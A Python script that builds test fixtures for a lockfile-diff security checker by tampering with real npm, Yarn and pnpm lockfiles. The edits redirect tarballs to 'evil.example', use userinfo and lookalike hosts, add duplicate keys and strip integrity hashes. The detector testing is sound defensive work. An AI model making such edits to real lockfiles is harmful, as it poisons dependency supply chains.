#!/usr/bin/env python3
"""Derive the security-signal fixtures from the package-manager-written basic
lockfiles.

usage: python3 -I attacks.py DATA_DIR

DATA_DIR is crates/lockdiff/tests/data. Reads npm/basic-v3.json and
npm/basic-v2.json (written by npm 12.2.3 and npm 8.19.4), yarn/basic-yarn1.lock
(yarn 1.22.22), yarn/basic-berry4.lock (Yarn 4.19.0), pnpm/basic-pnpm10.yaml
(pnpm 10, lockfile v9),
applies one documented edit per case and writes signals/<case>.json,
signals/yarn1-<case>.lock, signals/berry-<case>.lock and
signals/pnpm-<case>.yaml. Every edit is a text edit on the package manager's
own output, so each fixture differs from a real lockfile in exactly the lines
a malicious or careless commit would touch.

The cases and the signals each must raise are listed in CASES, YARN1, BERRY
and PNPM, and written to signals/cases.tsv; the Rust test
crates/lockdiff/tests/signals.rs asserts them, and oracle-drift checks that
the package manager reads every fixture as lockdiff does
(tests/data/oracle/signals/).
"""
import json
import os
import sys

MS_2_1_2_INTEGRITY = 'sha512-sGkPx+VjMtmA6MX27oA4FBFELFCZZ4S4XqeGOXCv68tT+jb3vk/RyaKWP0PTKyWtmLSM0b+adUTEvbs1PEaH2w=='
GIT_SHA = '1c1e3c3a6c2d5b5b4f4b8e4f0d6d7e5c9a3b2f10'

def entry_block(text, loc):
    """(start, end) of the JSON object text of packages[loc] in npm's 2-space layout."""
    key = f'    "{loc}": {{\n'
    start = text.index(key)
    end = text.index('\n    }', start) + len('\n    }')
    return start, end

def edit_entry(text, loc, fn):
    s, e = entry_block(text, loc)
    head = f'    "{loc}": '
    obj = json.loads(text[s + len(head):e])
    obj = fn(obj)
    body = json.dumps(obj, indent=2).replace('\n', '\n    ')
    return text[:s] + head + body + text[e:]

def set_fields(**kv):
    def f(o):
        for k, v in kv.items():
            if v is None:
                o.pop(k, None)
            else:
                o[k] = v
        return o
    return f

def case_integrity_changed(v3, v2):
    # same ms@2.1.3, the integrity of another tarball
    return v3, edit_entry(v3, 'node_modules/ms', set_fields(integrity=MS_2_1_2_INTEGRITY))

def case_resolved_mismatch(v3, v2):
    # the entry says ms@2.1.3; the URL fetches ms-evil
    return v3, edit_entry(v3, 'node_modules/ms', set_fields(
        resolved='https://registry.npmjs.org/ms-evil/-/ms-evil-2.1.3.tgz'))

def case_new_host_userinfo(v3, v2):
    # reads as registry.npmjs.org; the WHATWG host (what npm fetches) is evil.example
    return v3, edit_entry(v3, 'node_modules/debug', set_fields(
        resolved='https://registry.npmjs.org@evil.example/debug/-/debug-4.4.3.tgz'))

def case_new_host_lookalike(v3, v2):
    return v3, edit_entry(v3, 'node_modules/chalk', set_fields(
        resolved='https://registry.npmjs.org.evil.example/chalk/-/chalk-4.1.2.tgz'))

def case_duplicate_key(v3, v2):
    # a second "resolved" after the first: JSON.parse keeps the last one
    s, e = entry_block(v3, 'node_modules/ms')
    block = v3[s:e]
    line = '      "resolved": "https://registry.npmjs.org/ms/-/ms-2.1.3.tgz",\n'
    assert line in block
    evil = '      "resolved": "https://evil.example/ms/-/ms-2.1.3.tgz",\n'
    block = block.replace('      "license": "MIT"\n', '      "license": "MIT",\n' + evil.rstrip(',\n') + '\n')
    return v3, v3[:s] + block + v3[e:]

def case_sections_disagree(v3, v2):
    # npm 8 wrote both sections; edit only the v1 `dependencies` copy of ms
    d = json.loads(v2)
    d['dependencies']['ms']['version'] = '2.1.2'
    d['dependencies']['ms']['resolved'] = 'https://registry.npmjs.org/ms/-/ms-2.1.2.tgz'
    d['dependencies']['ms']['integrity'] = MS_2_1_2_INTEGRITY
    return v2, json.dumps(d, indent=2) + '\n'

def case_install_script(v3, v2):
    return v3, edit_entry(v3, 'node_modules/chalk', set_fields(hasInstallScript=True))

def case_git_source(v3, v2):
    return v3, edit_entry(v3, 'node_modules/ms', set_fields(
        resolved=f'git+ssh://git@github.com/vercel/ms.git#{GIT_SHA}', integrity=None))

def case_integrity_removed(v3, v2):
    return v3, edit_entry(v3, 'node_modules/chalk', set_fields(integrity=None))

def case_range_mismatch(v3, v2):
    # the root pins ms 2.1.3; the lockfile installs 3.0.0-canary.1
    return v3, edit_entry(v3, 'node_modules/ms', set_fields(
        version='3.0.0-canary.1',
        resolved='https://registry.npmjs.org/ms/-/ms-3.0.0-canary.1.tgz',
        integrity='sha512-kh8ARjh8rMN7Du2igDRO9QJnqCb2xYTJxyQYK7vJJS4TvLLmsbyhiKpSW+t+y26gyOyMd0riphX0GeWKU3ky5g=='))

def case_insecure_url(v3, v2):
    return v3, edit_entry(v3, 'node_modules/semver', set_fields(
        resolved='http://registry.npmjs.org/semver/-/semver-7.8.6.tgz'))

def case_integrity_missing(v3, v2):
    # a new transitive package without an integrity hash
    d = json.loads(v3)
    d['packages']['node_modules/chalk']['dependencies']['left-pad'] = '^1.3.0'
    pk = list(d['packages'].items())
    pk.append(('node_modules/left-pad', {
        'version': '1.3.0',
        'resolved': 'https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz',
        'license': 'WTFPL',
    }))
    d['packages'] = dict(sorted(pk, key=lambda kv: kv[0]))
    return v3, json.dumps(d, indent=2) + '\n'

# case -> (function, signal kinds the change must raise, exactly)
CASES = {
    'integrity-changed': (case_integrity_changed, ['integrity-changed']),
    'resolved-mismatch': (case_resolved_mismatch, ['resolved-mismatch']),
    'new-host-userinfo': (case_new_host_userinfo, ['new-host']),
    'new-host-lookalike': (case_new_host_lookalike, ['new-host']),
    'duplicate-key': (case_duplicate_key, ['new-host', 'duplicate-key']),
    'sections-disagree': (case_sections_disagree, ['sections-disagree']),
    'install-script': (case_install_script, ['install-script']),
    # git entries never carry integrity, so its loss is not a separate signal
    'git-source': (case_git_source, ['new-host', 'non-registry-source']),
    'integrity-removed': (case_integrity_removed, ['integrity-removed']),
    'range-mismatch': (case_range_mismatch, ['range-mismatch']),
    'insecure-url': (case_insecure_url, ['insecure-url']),
    'integrity-missing': (case_integrity_missing, ['integrity-missing']),
}

# --- yarn.lock v1 (yarn 1.22.22) ---------------------------------------------

def y1_block(text, key):
    """(start, end) of the entry whose key line is `key:`, up to its blank line."""
    start = text.index(f'\n{key}:\n') + 1
    end = text.find('\n\n', start)
    return start, (len(text) if end < 0 else end + 1)

def y1_set(text, key, field, value):
    """Set (value is a str), or drop (None), the `  field value` line of an entry."""
    s, e = y1_block(text, key)
    lines = text[s:e].split('\n')
    i = next((n for n, l in enumerate(lines) if l.startswith(f'  {field} ')), None)
    if value is None:
        assert i is not None
        del lines[i]
    elif i is None:
        lines.insert(2, f'  {field} {value}')
    else:
        lines[i] = f'  {field} {value}'
    return text[:s] + '\n'.join(lines) + text[e:]

MS_Y1 = 'ms@2.1.3, ms@^2.1.3'
MS_SHA1 = '574c8138ce1d2b5861f0b44579dbadd60c6615b2'

def y1_integrity_changed(t):
    return y1_set(t, MS_Y1, 'integrity', MS_2_1_2_INTEGRITY)

def y1_resolved_mismatch(t):
    return y1_set(t, MS_Y1, 'resolved', f'"https://registry.yarnpkg.com/ms-evil/-/ms-evil-2.1.3.tgz#{MS_SHA1}"')

def y1_new_host(t):
    return y1_set(t, 'chalk@^4.1.2', 'resolved',
                  '"https://registry.yarnpkg.com.evil.example/chalk/-/chalk-4.1.2.tgz#aac4e2b7734a740867aeb16bf02aad556a1e7a01"')

def y1_duplicate_key(t):
    # a second ms entry after the first: yarn 1 keeps the last one
    s, e = y1_block(t, MS_Y1)
    evil = t[s:e].replace('https://registry.yarnpkg.com/ms/', 'https://evil.example/ms/')
    return t + '\n' + evil

def y1_git_source(t):
    t = y1_set(t, MS_Y1, 'resolved', f'"git+https://github.com/vercel/ms.git#{GIT_SHA}"')
    return y1_set(t, MS_Y1, 'integrity', None)

def y1_integrity_removed(t):
    # without `integrity` yarn 1 falls back to the sha1 in the URL fragment; drop both
    t = y1_set(t, 'chalk@^4.1.2', 'resolved', '"https://registry.yarnpkg.com/chalk/-/chalk-4.1.2.tgz"')
    return y1_set(t, 'chalk@^4.1.2', 'integrity', None)

def y1_range_mismatch(t):
    # debug@^4.3.4 locked to 3.2.7
    t = y1_set(t, 'debug@^4.3.4', 'version', '"3.2.7"')
    t = y1_set(t, 'debug@^4.3.4', 'resolved',
               '"https://registry.yarnpkg.com/debug/-/debug-3.2.7.tgz#72580b7e9145fb39b6676f9c5e5fb100b934179a"')
    return y1_set(t, 'debug@^4.3.4', 'integrity',
                  'sha512-CFjzYYAi4ThfiQvizrFQevTTXHtnCqWfe7x1AhgEscTz6ZbLbfoLRLPugTQyBth6f8ZERVUSyWHFD/7Wu4t1XQ==')

def y1_insecure_url(t):
    return y1_set(t, 'semver@^7.5.0', 'resolved',
                  '"http://registry.yarnpkg.com/semver/-/semver-7.8.6.tgz#67c0cda133a3ceb6f70b803e67625bf969000424"')

def y1_integrity_missing(t):
    # a new transitive package with neither `integrity` nor a URL hash
    s, e = y1_block(t, 'chalk@^4.1.2')
    t = t[:e - 1] + '    left-pad "^1.3.0"\n' + t[e - 1:]
    return t.replace('\nms@2.1.3', '\nleft-pad@^1.3.0:\n  version "1.3.0"\n'
                     '  resolved "https://registry.yarnpkg.com/left-pad/-/left-pad-1.3.0.tgz"\n\nms@2.1.3')

YARN1 = {
    'integrity-changed': (y1_integrity_changed, ['integrity-changed']),
    'resolved-mismatch': (y1_resolved_mismatch, ['resolved-mismatch']),
    'new-host': (y1_new_host, ['new-host']),
    'duplicate-key': (y1_duplicate_key, ['new-host', 'duplicate-key']),
    'git-source': (y1_git_source, ['new-host', 'non-registry-source']),
    'integrity-removed': (y1_integrity_removed, ['integrity-removed']),
    'range-mismatch': (y1_range_mismatch, ['range-mismatch']),
    'insecure-url': (y1_insecure_url, ['insecure-url']),
    'integrity-missing': (y1_integrity_missing, ['integrity-missing']),
}

# --- Yarn 2+ (Yarn 4.19.0, __metadata version 8, cacheKey 10c0) ---------------

def berry_block(text, key):
    start = text.index(f'\n"{key}":\n') + 1
    end = text.find('\n\n', start)
    return start, (len(text) if end < 0 else end + 1)

def berry_set(text, key, field, value):
    s, e = berry_block(text, key)
    lines = text[s:e].split('\n')
    i = next((n for n, l in enumerate(lines) if l.startswith(f'  {field}: ')), None)
    if value is None:
        assert i is not None
        del lines[i]
    elif i is None:
        lines.insert(2, f'  {field}: {value}')
    else:
        lines[i] = f'  {field}: {value}'
    return text[:s] + '\n'.join(lines) + text[e:]

MS_BERRY = 'ms@npm:2.1.3, ms@npm:^2.1.3'
# the checksum of another archive (has-flag 4.0.0, from the same lockfile)
OTHER_CHECKSUM = '10c0/2e789c61b7888d66993e14e8331449e525ef42aac53c627cc53d1c3334e768bcb6abdc4f5f0de1478a25beec6f0bd62c7549058b7ac53e924040d4f301f02fd1'

def berry_integrity_changed(t):
    return berry_set(t, MS_BERRY, 'checksum', OTHER_CHECKSUM)

def berry_integrity_removed(t):
    return berry_set(t, 'chalk@npm:^4.1.2', 'checksum', None)

def berry_new_host(t):
    # the registry locator with an archive URL on another host: Yarn fetches from it
    return berry_set(t, MS_BERRY, 'resolution',
                     '"ms@npm:2.1.3::__archiveUrl=https%3A%2F%2Fevil.example%2Fms%2F-%2Fms-2.1.3.tgz"')

def berry_duplicate_key(t):
    # the same key twice: Yarn's YAML reader keeps the last value
    s, e = berry_block(t, MS_BERRY)
    evil = t[s:e].replace(t[s:e].split('checksum: ')[1].split('\n')[0], OTHER_CHECKSUM)
    return t + '\n' + evil

def berry_range_mismatch(t):
    # the workspace asks for debug ^3.0.0; the lockfile maps that range to 4.4.3
    t = t.replace('    debug: "npm:^4.3.4"\n    esbuild', '    debug: "npm:^3.0.0"\n    esbuild')
    return t.replace('\n"debug@npm:^4.3.4":\n', '\n"debug@npm:^3.0.0, debug@npm:^4.3.4":\n')

def berry_integrity_missing(t):
    t = t.replace('    supports-color: "npm:^7.1.0"\n  checksum: 10c0/4a3f',
                  '    left-pad: "npm:^1.3.0"\n    supports-color: "npm:^7.1.0"\n  checksum: 10c0/4a3f')
    return t.replace('\n"ms@npm:2.1.3', '\n"left-pad@npm:^1.3.0":\n  version: 1.3.0\n'
                     '  resolution: "left-pad@npm:1.3.0"\n  languageName: node\n  linkType: hard\n\n"ms@npm:2.1.3')

BERRY = {
    'integrity-changed': (berry_integrity_changed, ['integrity-changed']),
    'integrity-removed': (berry_integrity_removed, ['integrity-removed']),
    'new-host': (berry_new_host, ['new-host']),
    'duplicate-key': (berry_duplicate_key, ['integrity-changed', 'duplicate-key']),
    'range-mismatch': (berry_range_mismatch, ['range-mismatch']),
    'integrity-missing': (berry_integrity_missing, ['integrity-missing']),
}

# --- pnpm-lock.yaml (pnpm 10: v9; pnpm 8: v6) --------------------------------

def pnpm_resolution(text, key, value):
    """Replace the `resolution: {...}` line of packages[key]."""
    head = f'\n  {key}:\n    resolution: '
    s = text.index(head) + len(head)
    e = text.index('\n', s)
    return text[:s] + value + text[e:]

MS_INTEGRITY = 'sha512-6FlzubTLZG3J2a/NVCAleEhjzq5oxgHyaCU9yYXvcLsvoVaHJq/s5xXI6/XXP6tz7R9xAOtHnSO/tXtF3WRTlA=='

def pnpm_integrity_changed(v9):
    return pnpm_resolution(v9, 'ms@2.1.3', '{integrity: ' + MS_2_1_2_INTEGRITY + '}')

def pnpm_new_host(v9):
    return pnpm_resolution(v9, 'ms@2.1.3',
        '{integrity: ' + MS_INTEGRITY + ', tarball: https://evil.example/ms/-/ms-2.1.3.tgz}')

def pnpm_resolved_mismatch(v9):
    return pnpm_resolution(v9, 'ms@2.1.3',
        '{integrity: ' + MS_INTEGRITY + ', tarball: https://registry.npmjs.org/ms/-/ms-2.1.2.tgz}')

def pnpm_integrity_removed(v9):
    return pnpm_resolution(v9, 'chalk@4.1.2', '{tarball: https://registry.npmjs.org/chalk/-/chalk-4.1.2.tgz}')

def pnpm_range_mismatch(v9):
    # the root declares debug ^3.0.0; the lockfile installs 4.4.3
    old = '      debug:\n        specifier: ^4.3.4\n'
    assert old in v9
    return v9.replace(old, '      debug:\n        specifier: ^3.0.0\n')

def pnpm_insecure_url(v9):
    return pnpm_resolution(v9, 'semver@7.8.6',
        '{integrity: sha512-9lpSSU4Mly3mrtruwLs1eLK6+gzbzqeBFwRNjIjE+9LuDpWdYctrQlQ3ej1Ilgi7gknpsTRnPoLP8DpCHqHIJw==, '
        'tarball: http://registry.npmjs.org/semver/-/semver-7.8.6.tgz}')

PNPM = {
    'integrity-changed': (pnpm_integrity_changed, ['integrity-changed']),
    'new-host': (pnpm_new_host, ['new-host']),
    'resolved-mismatch': (pnpm_resolved_mismatch, ['resolved-mismatch']),
    'integrity-removed': (pnpm_integrity_removed, ['integrity-removed']),
    'range-mismatch': (pnpm_range_mismatch, ['range-mismatch']),
    'insecure-url': (pnpm_insecure_url, ['insecure-url']),
}

def main():
    data = sys.argv[1]
    read = lambda p: open(os.path.join(data, p)).read()
    v3, v2 = read('npm/basic-v3.json'), read('npm/basic-v2.json')
    out = os.path.join(data, 'signals')
    os.makedirs(out, exist_ok=True)
    expect = []

    def emit(name, after, base, kinds):
        with open(os.path.join(out, name), 'w') as f:
            f.write(after)
        expect.append(f'signals/{name}\t{base}\t{",".join(kinds)}')

    for name, (fn, kinds) in CASES.items():
        before, after = fn(v3, v2)
        emit(f'{name}.json', after, 'npm/basic-v3.json' if before == v3 else 'npm/basic-v2.json', kinds)
    y1 = read('yarn/basic-yarn1.lock')
    for name, (fn, kinds) in YARN1.items():
        emit(f'yarn1-{name}.lock', fn(y1), 'yarn/basic-yarn1.lock', kinds)
    b4 = read('yarn/basic-berry4.lock')
    for name, (fn, kinds) in BERRY.items():
        emit(f'berry-{name}.lock', fn(b4), 'yarn/basic-berry4.lock', kinds)
    v9 = read('pnpm/basic-pnpm10.yaml')
    for name, (fn, kinds) in PNPM.items():
        emit(f'pnpm-{name}.yaml', fn(v9), 'pnpm/basic-pnpm10.yaml', kinds)
    with open(os.path.join(out, 'cases.tsv'), 'w') as f:
        f.write('# after\tbefore (both under tests/data)\tsignals the change must raise, in report order\n')
        f.write('\n'.join(expect) + '\n')

main()
